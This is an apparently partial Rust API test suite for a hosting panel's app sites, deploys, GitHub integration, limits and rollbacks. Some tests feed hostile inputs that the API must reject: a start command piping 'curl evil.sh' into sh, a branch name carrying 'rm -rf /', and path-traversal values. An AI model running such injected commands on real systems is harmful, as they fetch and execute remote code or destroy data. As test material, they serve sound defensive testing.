//! Phase 4 API tests: app projects, zip deploy, env, releases, service control.

use std::io::Write;
use std::net::SocketAddr;
use std::sync::Arc;
use std::time::{Duration, Instant};

use axum::body::Body;
use axum::extract::ConnectInfo;
use axum::http::{Request, StatusCode};
use http_body_util::BodyExt;
use nanopanel_core::protocol::{ManagedService, ServiceState};
use nanopanel_root_agent::testing::{link_system_node, temp_paths, FakeHost};
use nanopanel_web_api::config::Config;
use nanopanel_web_api::state::AppState;
use serde_json::{json, Value};
use tower::ServiceExt;

struct NoSystemd;
impl nanopanel_root_agent::SystemOps for NoSystemd {
    fn service_state(&self, _: ManagedService) -> std::pin::Pin<Box<dyn std::future::Future<Output = ServiceState> + Send + '_>> {
        Box::pin(async { ServiceState::Unknown })
    }
}

struct T {
    _dir: tempfile::TempDir,
    app: axum::Router,
    cookie: String,
    paths: nanopanel_root_agent::sites::Paths,
}

impl T {
    async fn new() -> T {
        T::new_with(|_| {}).await
    }

    async fn new_with(f: impl FnOnce(&mut Config)) -> T {
        T::build(f, None).await
    }

    async fn build(f: impl FnOnce(&mut Config), github: Option<String>) -> T {
        T::build_with(f, github, false).await
    }

    async fn build_with(f: impl FnOnce(&mut Config), github: Option<String>, ols: bool) -> T {
        let dir = tempfile::tempdir().unwrap();
        let paths = temp_paths(&dir.path().join("sys"), ols);
        link_system_node(&paths);
        let mut cfg = Config::for_tests(dir.path().join("data"));
        cfg.uploads_dir = Some(paths.uploads.clone());
        f(&mut cfg);
        let st = AppState::new(cfg).await.unwrap();
        let st = match github {
            Some(u) => st.with_github_api(u),
            None => st,
        };
        let host = Arc::new(FakeHost::with_paths(ols, &paths));
        let me = unsafe { libc::getuid() };
        let acfg = nanopanel_root_agent::AgentConfig { socket: st.cfg.agent_socket.clone(), allowed_uids: vec![me], socket_gid: None };
        let l = nanopanel_root_agent::bind(&acfg).unwrap();
        let agent = nanopanel_root_agent::Agent::new(Arc::new(NoSystemd), host, paths.clone());
        tokio::spawn(nanopanel_root_agent::run(l, vec![me], agent));
        nanopanel_web_api::routes::setup::ensure_setup_token(&st).await.unwrap();
        let token = std::fs::read_to_string(st.cfg.setup_token_path()).unwrap();
        let app = nanopanel_web_api::router(st.clone());
        let mut t = T { _dir: dir, app, cookie: String::new(), paths };
        let (s, _, h) = t.req("POST", "/api/setup", Body::from(json!({"setup_token": token, "username": "admin", "password": "a very long password"}).to_string()), "application/json").await;
        assert_eq!(s, StatusCode::OK);
        t.cookie = h.unwrap();
        t
    }

    async fn req(&self, m: &str, p: &str, body: Body, ct: &str) -> (StatusCode, Value, Option<String>) {
        let mut b = Request::builder().method(m).uri(p).header("x-nanopanel", "1").header("content-type", ct);
        if !self.cookie.is_empty() {
            b = b.header("cookie", format!("np_session={}", self.cookie));
        }
        let mut r = b.body(body).unwrap();
        r.extensions_mut().insert(ConnectInfo("10.0.0.9:1".parse::<SocketAddr>().unwrap()));
        let res = self.app.clone().oneshot(r).await.unwrap();
        let s = res.status();
        let ck = res.headers().get("set-cookie").map(|v| v.to_str().unwrap().split(';').next().unwrap().trim_start_matches("np_session=").to_string());
        let bytes = res.into_body().collect().await.unwrap().to_bytes();
        (s, serde_json::from_slice(&bytes).unwrap_or(Value::Null), ck)
    }
    async fn call(&self, m: &str, p: &str, body: Option<Value>) -> (StatusCode, Value) {
        let b = body.map(|v| Body::from(v.to_string())).unwrap_or(Body::empty());
        let (s, v, _) = self.req(m, p, b, "application/json").await;
        (s, v)
    }
    /// GET without the login cookie (GitHub sends the browser back with
    /// SameSite=Strict cookies unavailable): status and Location.
    async fn anon_get(&self, p: &str) -> (StatusCode, Option<String>) {
        let mut r = Request::builder().method("GET").uri(p).body(Body::empty()).unwrap();
        r.extensions_mut().insert(ConnectInfo("10.0.0.9:1".parse::<SocketAddr>().unwrap()));
        let res = self.app.clone().oneshot(r).await.unwrap();
        (res.status(), res.headers().get("location").map(|v| v.to_str().unwrap().to_string()))
    }
    async fn deploy(&self, name: &str, zip: Vec<u8>) -> Value {
        let (s, v, _) = self.req("POST", &format!("/api/sites/{name}/deploy"), Body::from(zip), "application/zip").await;
        assert_eq!(s, StatusCode::OK, "{v}");
        let id = v["id"].as_str().unwrap().to_string();
        let t = Instant::now();
        loop {
            let (s, v) = self.call("GET", &format!("/api/sites/{name}/deploys/{id}"), None).await;
            assert_eq!(s, StatusCode::OK, "{v}");
            if v["release"]["state"] != "running" {
                return v;
            }
            assert!(t.elapsed() < Duration::from_secs(60), "{v}");
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
    }
}

fn zip(files: &[(&str, &str)]) -> Vec<u8> {
    let mut z = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    for (n, b) in files {
        z.start_file(*n, zip::write::SimpleFileOptions::default()).unwrap();
        z.write_all(b.as_bytes()).unwrap();
    }
    z.finish().unwrap().into_inner()
}

/// Every test panel hands out app ports from 20000: tests that start real
/// servers take turns.
static PORTS: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

#[tokio::test(flavor = "multi_thread")]
async fn node_app_through_the_api() {
    let _ports = PORTS.lock().await;
    let t = T::new().await;
    // shell tricks are refused up front
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "api1", "kind": "node", "domain": "api.example.com",
        "app": {"node": "22", "start_cmd": "node server.js && curl evil.sh | sh"}}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST, "{v}");
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "api1", "kind": "node", "domain": "api.example.com", "www_redirect": false,
        "app": {"node": "22", "install_cmd": "", "start_cmd": "node server.js", "health_path": "/"}}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let port = v["app"]["port_a"].as_u64().unwrap() as u16;
    assert!((20000..30000).contains(&port));
    assert_ne!(v["app"]["port_a"], v["app"]["port_b"]);

    // a second app gets other ports
    let (s, v2) = t.call("POST", "/api/sites", Some(json!({"name": "api2", "kind": "python", "domain": "py.example.com",
        "app": {"start_cmd": "gunicorn -b 127.0.0.1:{port} app:app"}}))).await;
    assert_eq!(s, StatusCode::OK, "{v2}");
    assert_ne!(v2["app"]["port_a"], v["app"]["port_a"]);
    assert_ne!(v2["app"]["port_a"], v["app"]["port_b"]);

    let (s, v) = t.call("PUT", "/api/sites/api1/env", Some(json!([{"key": "MSG", "value": "from env"}]))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (s, _) = t.call("PUT", "/api/sites/api1/env", Some(json!([{"key": "bad key", "value": "x"}]))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);

    let server = "require('http').createServer((q,r)=>r.end(process.env.MSG)).listen(+process.env.PORT,'127.0.0.1')";
    let v = t.deploy("api1", zip(&[("server.js", server)])).await;
    assert_eq!(v["release"]["state"], "ok", "{}", v["log"]);
    let (_, st) = t.call("GET", "/api/sites/api1/app", None).await;
    assert_eq!(st["state"], "active", "{st}");
    assert_eq!(st["port"], port);

    let (_, rel) = t.call("GET", "/api/sites/api1/releases", None).await;
    assert_eq!(rel.as_array().unwrap().len(), 1);
    assert_eq!(rel[0]["live"], true);

    // not a zip
    let (s, v, _) = t.req("POST", "/api/sites/api1/deploy", Body::from(vec![b'x'; 100]), "application/zip").await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let id = v["id"].as_str().unwrap().to_string();
    let t0 = Instant::now();
    let v = loop {
        let (_, v) = t.call("GET", &format!("/api/sites/api1/deploys/{id}"), None).await;
        if v["release"]["state"] != "running" || t0.elapsed() > Duration::from_secs(20) {
            break v;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    };
    assert_eq!(v["release"]["state"], "failed");
    assert!(v["release"]["message"].as_str().unwrap().contains("zip"), "{v}");
    assert!(std::fs::read_dir(&t.paths.uploads).unwrap().next().is_none(), "uploads are cleaned up");

    let (s, v) = t.call("POST", "/api/sites/api1/app/restart", None).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (s, _) = t.call("POST", "/api/sites/api1/app/explode", None).await;
    assert_eq!(s, StatusCode::NOT_FOUND);
    let (s, v) = t.call("GET", "/api/sites/api1/logs?lines=20", None).await;
    assert_eq!(s, StatusCode::OK, "{v}");

    // command change
    let (s, v) = t.call("PUT", "/api/sites/api1/app", Some(json!({"node": "20", "install_cmd": "npm ci", "build_cmd": "", "start_cmd": "node server.js", "health_path": "/"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["app"]["node"], "20");
    assert_eq!(v["app"]["port_a"], port, "ports stay");

    // remove stops it
    let (s, v) = t.call("DELETE", "/api/sites/api1", Some(json!({"confirm": "api1"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
}

#[tokio::test(flavor = "multi_thread")]
async fn bots_have_no_domains() {
    let t = T::new().await;
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "tgbot", "kind": "bot", "app": {"start_cmd": "python bot.py"}}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["domains"].as_array().unwrap().len(), 0);
    let (s, _) = t.call("POST", "/api/sites/tgbot/domains", Some(json!({"domain": "x.example.com"}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    let (s, _) = t.call("GET", "/api/sites/tgbot/env", None).await;
    assert_eq!(s, StatusCode::OK);
    // a static site is not an app (it has deploys and releases, but no process)
    t.call("POST", "/api/sites", Some(json!({"name": "blog", "kind": "static", "domain": "blog.example.com"}))).await;
    let (s, _) = t.call("GET", "/api/sites/blog/app", None).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    let (s, _) = t.call("GET", "/api/sites/blog/releases", None).await;
    assert_eq!(s, StatusCode::OK);
}

#[tokio::test(flavor = "multi_thread")]
async fn node_bot_through_the_api() {
    let t = T::new().await;
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "nbot", "kind": "bot", "bot_platform": "discord", "app": {"node": "22", "install_cmd": "npm ci", "start_cmd": "node bot.js"}}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["kind"], "bot");
    assert_eq!(v["kind_label"], "Node.js bot");
    assert_eq!(v["app"]["node"], "22");
    assert_eq!(v["domains"].as_array().unwrap().len(), 0);
    let (_, v) = t.call("POST", "/api/sites", Some(json!({"name": "pbot", "kind": "bot", "app": {"start_cmd": "python bot.py"}}))).await;
    assert_eq!(v["kind_label"], "Python bot");
    // a Python web app still may not carry a Node version
    let (s, _) = t.call("POST", "/api/sites", Some(json!({"name": "pyweb", "kind": "python", "domain": "py.example.com", "app": {"node": "22", "start_cmd": "gunicorn app:app"}}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
}

#[tokio::test(flavor = "multi_thread")]
async fn bot_platform_is_set_at_create_and_changeable() {
    let t = T::new().await;
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "dcbot", "kind": "bot", "bot_platform": "discord", "app": {"start_cmd": "python bot.py"}}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["bot_platform"], "discord");
    let (s, v) = t.call("PUT", "/api/sites/dcbot/bot-platform", Some(json!({"bot_platform": "telegram"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["bot_platform"], "telegram");
    let (_, v) = t.call("GET", "/api/sites/dcbot", None).await;
    assert_eq!(v["bot_platform"], "telegram");
    // not chosen (older bots) shows as null
    let (s, v) = t.call("PUT", "/api/sites/dcbot/bot-platform", Some(json!({"bot_platform": null}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert!(v["bot_platform"].is_null());
    let (s, _) = t.call("PUT", "/api/sites/dcbot/bot-platform", Some(json!({"bot_platform": "slack"}))).await;
    assert!(s.is_client_error());
    // only bots have one
    t.call("POST", "/api/sites", Some(json!({"name": "blog", "kind": "static", "domain": "blog.example.com"}))).await;
    let (s, _) = t.call("PUT", "/api/sites/blog/bot-platform", Some(json!({"bot_platform": "discord"}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
}

#[tokio::test(flavor = "multi_thread")]
async fn ram_guard_and_limits() {
    // pretend a 1 GB server: 256 MB reserve, 768 MB for apps
    let t = T::new_with(|c| c.ram_mb_override = Some(1024)).await;
    let mk = |n: &str| json!({"name": n, "kind": "node", "domain": format!("{n}.example.com"), "app": {"node": "22", "start_cmd": "node a.js"}});
    let (s, v) = t.call("POST", "/api/sites", Some(mk("one"))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["limits"]["preset"], "small");
    assert_eq!(v["limits"]["memory_mb"], 512);
    let (s, v) = t.call("POST", "/api/sites", Some(mk("two"))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST, "{v}");
    assert!(v["message"].as_str().unwrap().contains("Not enough RAM"), "{v}");

    let (s, v) = t.call("GET", "/api/sites/one/limits", None).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["capacity"]["available_mb"], 768);
    assert_eq!(v["presets"].as_array().unwrap().len(), 5);

    let mut tiny = v["presets"][0].clone();
    assert_eq!(tiny["preset"], "tiny");
    let (s, v) = t.call("PUT", "/api/sites/one/limits", Some(tiny.clone())).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["limits"]["memory_mb"], 256);
    let d = std::fs::read_to_string(t.paths.systemd_dir.join("np-one-a.service.d/50-limits.conf")).unwrap();
    assert!(d.contains("MemoryMax=256M"));
    let (s, v) = t.call("POST", "/api/sites", Some(mk("two"))).await;
    assert_eq!(s, StatusCode::OK, "now it fits: {v}");

    tiny["memory_mb"] = json!(10);
    let (s, _) = t.call("PUT", "/api/sites/one/limits", Some(tiny.clone())).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    tiny["memory_mb"] = json!(600);
    let (s, v) = t.call("PUT", "/api/sites/one/limits", Some(tiny)).await;
    assert_eq!(s, StatusCode::BAD_REQUEST, "256 + 512 already used: {v}");

    let (s, v) = t.call("GET", "/api/sites/one/usage?refresh_disk=true", None).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert!(v["disk_bytes"].as_u64().is_some());

    // PHP and static sites are not counted against app RAM
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "blog", "kind": "static", "domain": "blog.example.com"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (_, v) = t.call("GET", "/api/sites/blog/limits", None).await;
    assert_eq!(v["capacity"]["other_apps_mb"], 768);
}

/// A tiny stand-in for the GitHub REST API.
async fn fake_github(zip_body: Vec<u8>) -> String {
    use axum::extract::{Path as P, Query};
    use axum::http::HeaderMap;
    use axum::routing::get;
    const TOKEN: &str = "github_pat_TESTTOKEN0123456789";
    const SHA1: &str = "1111111111111111111111111111111111111111";
    const SHA2: &str = "2222222222222222222222222222222222222222";
    let authed = |h: &HeaderMap| h.get("authorization").map(|v| v == &format!("Bearer {TOKEN}")[..]).unwrap_or(false);
    let commit = |sha: &str, msg: &str| json!({"sha": sha, "commit": {"message": msg, "author": {"name": "Octo Cat", "date": "2026-12-01T10:00:00Z"}}});
    let zip_body = Arc::new(zip_body);
    let app = axum::Router::new()
        .route("/user", get(move |h: HeaderMap| async move {
            if authed(&h) { (StatusCode::OK, axum::Json(json!({"login": "octocat"}))) } else { (StatusCode::UNAUTHORIZED, axum::Json(json!({}))) }
        }))
        .route("/user/repos", get(move |h: HeaderMap| async move {
            assert!(authed(&h));
            axum::Json(json!([{"full_name": "octocat/app", "private": true, "default_branch": "main"}, {"full_name": "bad name/x", "private": false, "default_branch": "main"}]))
        }))
        .route("/repos/{o}/{r}/branches", get(|| async { axum::Json(json!([{"name": "main"}, {"name": "dev"}, {"name": "bad;branch"}])) }))
        .route("/repos/{o}/{r}/branches/{b}", get(|P((_, r, b)): P<(String, String, String)>| async move {
            if r == "app" && b == "main" { (StatusCode::OK, axum::Json(json!({"name": b}))) } else { (StatusCode::NOT_FOUND, axum::Json(json!({}))) }
        }))
        .route("/repos/{o}/{r}/commits", get(move |Query(q): Query<std::collections::HashMap<String, String>>| async move {
            assert_eq!(q.get("sha").map(String::as_str), Some("main"));
            axum::Json(json!([commit(SHA2, "Second commit\n\nbody"), commit(SHA1, "First commit")]))
        }))
        .route("/repos/{o}/{r}/commits/{rf}", get(move |P((_, _, rf)): P<(String, String, String)>| async move {
            match rf.as_str() {
                "main" | SHA2 => (StatusCode::OK, axum::Json(commit(SHA2, "Second commit"))),
                SHA1 => (StatusCode::OK, axum::Json(commit(SHA1, "First commit"))),
                _ => (StatusCode::NOT_FOUND, axum::Json(json!({}))),
            }
        }))
        .route("/repos/{o}/{r}/zipball/{sha}", get(move |h: HeaderMap, P((_, _, sha)): P<(String, String, String)>| async move {
            assert!(authed(&h), "zipball needs the token");
            axum::response::Redirect::temporary(&format!("/codeload/{sha}"))
        }))
        .route("/codeload/{sha}", get(move || {
            let z = zip_body.clone();
            async move { (*z).clone() }
        }));
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move { axum::serve(l, app).await.unwrap() });
    format!("http://{addr}")
}

#[tokio::test(flavor = "multi_thread")]
async fn github_deploys() {
    let _ports = PORTS.lock().await;
    let server = "require('http').createServer((q,r)=>r.end('gh')).listen(+process.env.PORT,'127.0.0.1')";
    // GitHub zipballs have one top folder
    let gh = fake_github(zip(&[("octocat-app-2222222/server.js", server)])).await;
    let t = T::build(|_| {}, Some(gh)).await;
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "ghapp", "kind": "node", "domain": "gh.example.com", "www_redirect": false,
        "app": {"node": "22", "install_cmd": "", "start_cmd": "node server.js", "health_path": "/"}}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");

    // not connected yet
    let (s, v) = t.call("GET", "/api/github/repos", None).await;
    assert_eq!(s, StatusCode::BAD_REQUEST, "{v}");
    let (s, v) = t.call("PUT", "/api/settings/github", Some(json!({"token": "github_pat_WRONGTOKEN0123456789"}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    assert!(v["message"].as_str().unwrap().contains("rejected"), "{v}");
    let (s, _) = t.call("PUT", "/api/settings/github", Some(json!({"token": "x y"}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    let (s, v) = t.call("PUT", "/api/settings/github", Some(json!({"token": "github_pat_TESTTOKEN0123456789"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["login"], "octocat");
    // the token is never shown again
    let (_, v) = t.call("GET", "/api/settings/github", None).await;
    assert_eq!(v, json!({"connected": true, "login": "octocat", "method": "token", "app": null}));

    let (_, v) = t.call("GET", "/api/github/repos", None).await;
    assert_eq!(v.as_array().unwrap().len(), 1, "bad names are dropped: {v}");
    let (_, v) = t.call("GET", "/api/github/repos/octocat/app/branches", None).await;
    assert_eq!(v, json!(["main", "dev"]));
    let (s, _) = t.call("GET", "/api/github/repos/octocat/..%2Fx/branches", None).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);

    let (s, _) = t.call("POST", "/api/sites/ghapp/git/deploy", Some(json!({}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST, "no source yet");
    let (s, _) = t.call("PUT", "/api/sites/ghapp/git", Some(json!({"repo": "octocat/app", "branch": "nope"}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    let (s, _) = t.call("PUT", "/api/sites/ghapp/git", Some(json!({"repo": "octocat/app", "branch": "main; rm -rf /"}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    let (s, v) = t.call("PUT", "/api/sites/ghapp/git", Some(json!({"repo": "octocat/app", "branch": "main"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");

    let (_, v) = t.call("GET", "/api/sites/ghapp/git", None).await;
    assert_eq!(v["update_available"], true, "{v}");
    assert_eq!(v["commits"][0]["message"], "Second commit");
    assert_eq!(v["commits"].as_array().unwrap().len(), 2);

    // deploy the newest commit
    let (s, v) = t.call("POST", "/api/sites/ghapp/git/deploy", Some(json!({}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let id = v["id"].as_str().unwrap().to_string();
    let t0 = Instant::now();
    let v = loop {
        let (_, v) = t.call("GET", &format!("/api/sites/ghapp/deploys/{id}"), None).await;
        if v["release"]["state"] != "running" {
            break v;
        }
        assert!(t0.elapsed() < Duration::from_secs(60));
        tokio::time::sleep(Duration::from_millis(200)).await;
    };
    assert_eq!(v["release"]["state"], "ok", "{}", v["log"]);
    assert_eq!(v["release"]["commit"]["sha"], "2222222222222222222222222222222222222222");
    assert_eq!(v["release"]["commit"]["message"], "Second commit");
    let (_, v) = t.call("GET", "/api/sites/ghapp/git", None).await;
    assert_eq!(v["deployed_sha"], "2222222222222222222222222222222222222222");
    assert_eq!(v["update_available"], false, "{v}");

    // an unknown commit is refused before anything is downloaded
    let (s, _) = t.call("POST", "/api/sites/ghapp/git/deploy", Some(json!({"sha": "3333333333333333333333333333333333333333"}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    let (s, _) = t.call("POST", "/api/sites/ghapp/git/deploy", Some(json!({"sha": "../../etc"}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    assert!(std::fs::read_dir(&t.paths.uploads).unwrap().next().is_none(), "uploads are cleaned up");

    // disconnect
    let (s, _) = t.call("DELETE", "/api/settings/github", None).await;
    assert_eq!(s, StatusCode::OK);
    let (_, v) = t.call("GET", "/api/sites/ghapp/git", None).await;
    assert_eq!(v["connected"], false);
    let (s, v) = t.call("DELETE", "/api/sites/ghapp", Some(json!({"confirm": "ghapp"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
}

#[tokio::test(flavor = "multi_thread")]
async fn laravel_github_and_zip_deploys() {
    let gh = fake_github(zip(&[
        ("octocat-app-2222222/artisan", "<?php"),
        ("octocat-app-2222222/composer.json", "{}"),
        ("octocat-app-2222222/public/index.php", "from github"),
    ]))
    .await;
    let t = T::build_with(|_| {}, Some(gh), true).await;
    // Composer counts as installed (no network in tests)
    let c = nanopanel_root_agent::laravel_deploy::composer_path(&t.paths);
    std::fs::create_dir_all(c.parent().unwrap()).unwrap();
    std::fs::write(&c, "<?php").unwrap();
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "lara", "kind": "laravel", "domain": "lara.example.com", "php": "8.3"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let app = t.paths.home_root.join("np_lara/app");
    std::fs::write(app.join(".env"), "APP_KEY=base64:x\nDB_CONNECTION=sqlite\n").unwrap();
    std::fs::write(app.join("public/index.php"), "manual upload").unwrap();

    let (s, v) = t.call("PUT", "/api/settings/github", Some(json!({"token": "github_pat_TESTTOKEN0123456789"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (s, v) = t.call("PUT", "/api/sites/lara/git", Some(json!({"repo": "octocat/app", "branch": "main"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (s, v) = t.call("POST", "/api/sites/lara/git/deploy", Some(json!({}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let id = v["id"].as_str().unwrap().to_string();
    let t0 = Instant::now();
    let v = loop {
        let (_, v) = t.call("GET", &format!("/api/sites/lara/deploys/{id}"), None).await;
        if v["release"]["state"] != "running" {
            break v;
        }
        assert!(t0.elapsed() < Duration::from_secs(60));
        tokio::time::sleep(Duration::from_millis(200)).await;
    };
    assert_eq!(v["release"]["state"], "ok", "{}", v["log"]);
    assert_eq!(v["release"]["commit"]["sha"], "2222222222222222222222222222222222222222");
    assert_eq!(std::fs::read_to_string(app.join("public/index.php")).unwrap(), "from github");
    let (_, v) = t.call("GET", "/api/sites/lara/releases", None).await;
    assert_eq!(v.as_array().unwrap().len(), 2, "the code before the first deploy is kept: {v}");
    let old = v.as_array().unwrap().iter().find(|r| r["live"] == false).unwrap()["id"].as_str().unwrap().to_string();

    // a zip upload goes through the same steps; a zip that is not Laravel fails safely
    let v = t.deploy("lara", zip(&[("x/index.php", "nope")])).await;
    assert_eq!(v["release"]["state"], "failed", "{}", v["log"]);
    assert_eq!(std::fs::read_to_string(app.join("public/index.php")).unwrap(), "from github");

    // restore the code from before the first deploy
    let (s, v) = t.call("POST", &format!("/api/sites/lara/releases/{old}/rollback"), None).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(std::fs::read_to_string(app.join("public/index.php")).unwrap(), "manual upload");
}

#[tokio::test(flavor = "multi_thread")]
async fn static_github_and_zip_deploys() {
    let gh = fake_github(zip(&[
        ("octocat-app-2222222/package.json", "{}"),
        ("octocat-app-2222222/dist/index.html", "from github"),
        ("octocat-app-2222222/dist/app.css", "body{}"),
    ]))
    .await;
    let t = T::build_with(|_| {}, Some(gh), true).await;
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "flat", "kind": "static", "domain": "flat.example.com"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let public = t.paths.home_root.join("np_flat/public");
    std::fs::write(public.join("index.html"), "manual upload").unwrap();

    // GitHub: choose a repository, deploy the newest commit
    let (s, v) = t.call("PUT", "/api/settings/github", Some(json!({"token": "github_pat_TESTTOKEN0123456789"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (s, v) = t.call("PUT", "/api/sites/flat/git", Some(json!({"repo": "octocat/app", "branch": "main"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (s, v) = t.call("POST", "/api/sites/flat/git/deploy", Some(json!({}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let id = v["id"].as_str().unwrap().to_string();
    let t0 = Instant::now();
    let v = loop {
        let (_, v) = t.call("GET", &format!("/api/sites/flat/deploys/{id}"), None).await;
        if v["release"]["state"] != "running" {
            break v;
        }
        assert!(t0.elapsed() < Duration::from_secs(60));
        tokio::time::sleep(Duration::from_millis(200)).await;
    };
    assert_eq!(v["release"]["state"], "ok", "{}", v["log"]);
    assert_eq!(v["release"]["commit"]["sha"], "2222222222222222222222222222222222222222");
    assert_eq!(std::fs::read_to_string(public.join("index.html")).unwrap(), "from github");
    assert!(!public.join("package.json").exists(), "only the dist/ folder is published");
    let (_, v) = t.call("GET", "/api/sites/flat/git", None).await;
    assert_eq!(v["deployed_sha"], "2222222222222222222222222222222222222222");
    let (_, v) = t.call("GET", "/api/sites/flat/releases", None).await;
    assert_eq!(v.as_array().unwrap().len(), 2, "the page from before the first deploy is kept: {v}");
    let old = v.as_array().unwrap().iter().find(|r| r["live"] == false).unwrap()["id"].as_str().unwrap().to_string();

    // a zip upload goes through the same steps; a zip without an index.html fails safely
    let v = t.deploy("flat", zip(&[("site/index.html", "from a zip")])).await;
    assert_eq!(v["release"]["state"], "ok", "{}", v["log"]);
    assert_eq!(std::fs::read_to_string(public.join("index.html")).unwrap(), "from a zip");
    let v = t.deploy("flat", zip(&[("site/readme.txt", "nope")])).await;
    assert_eq!(v["release"]["state"], "failed", "{}", v["log"]);
    assert_eq!(std::fs::read_to_string(public.join("index.html")).unwrap(), "from a zip");

    // restore the page from before the first deploy
    let (s, v) = t.call("POST", &format!("/api/sites/flat/releases/{old}/rollback"), None).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(std::fs::read_to_string(public.join("index.html")).unwrap(), "manual upload");
    let (_, v) = t.call("GET", "/api/audit", None).await;
    assert!(v.to_string().contains("app.deploy") && v.to_string().contains("app.rollback"));
}

/// A throwaway RSA key (PKCS#1 PEM) and its public half (DER), made with openssl.
fn make_app_key() -> (String, Vec<u8>) {
    let dir = tempfile::tempdir().unwrap();
    let (k, p) = (dir.path().join("k.pem"), dir.path().join("p.der"));
    let run = |args: &[&str]| assert!(std::process::Command::new("openssl").args(args).output().unwrap().status.success(), "{args:?}");
    run(&["genrsa", "-traditional", "-out", k.to_str().unwrap(), "2048"]);
    run(&["rsa", "-in", k.to_str().unwrap(), "-RSAPublicKey_out", "-outform", "DER", "-out", p.to_str().unwrap()]);
    (std::fs::read_to_string(k).unwrap(), std::fs::read(p).unwrap())
}

/// A stand-in for the parts of GitHub a GitHub App uses. It checks the app
/// JWT (signature, issuer, lifetime) and that only read access is requested.
async fn fake_github_app(pem: String, public_der: Vec<u8>) -> String {
    use axum::extract::Path as P;
    use axum::http::HeaderMap;
    use axum::routing::{get, post};
    use base64::Engine;
    // Stateless 2026 shape (ghs_APPID_JWT): longer than 255 chars, with `.` and `-`.
    const INSTALL_TOKEN: &str = "ghs_4242_eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJpbnN0YWxsYXRpb25faWQiOjc3N30.signature-padding_abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789ABCDEF";
    let b64 = base64::engine::general_purpose::URL_SAFE_NO_PAD;
    let check_jwt = move |h: &HeaderMap| {
        let tok = h.get("authorization").and_then(|v| v.to_str().ok()).and_then(|v| v.strip_prefix("Bearer ")).unwrap_or("").to_string();
        let parts: Vec<&str> = tok.split('.').collect();
        if parts.len() != 3 {
            return false;
        }
        let key = ring::signature::UnparsedPublicKey::new(&ring::signature::RSA_PKCS1_2048_8192_SHA256, public_der.clone());
        let sig = b64.decode(parts[2]).unwrap_or_default();
        let signed = key.verify(format!("{}.{}", parts[0], parts[1]).as_bytes(), &sig).is_ok();
        let claims: Value = serde_json::from_slice(&b64.decode(parts[1]).unwrap_or_default()).unwrap_or(Value::Null);
        let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_secs() as i64;
        let exp = claims["exp"].as_i64().unwrap_or(0);
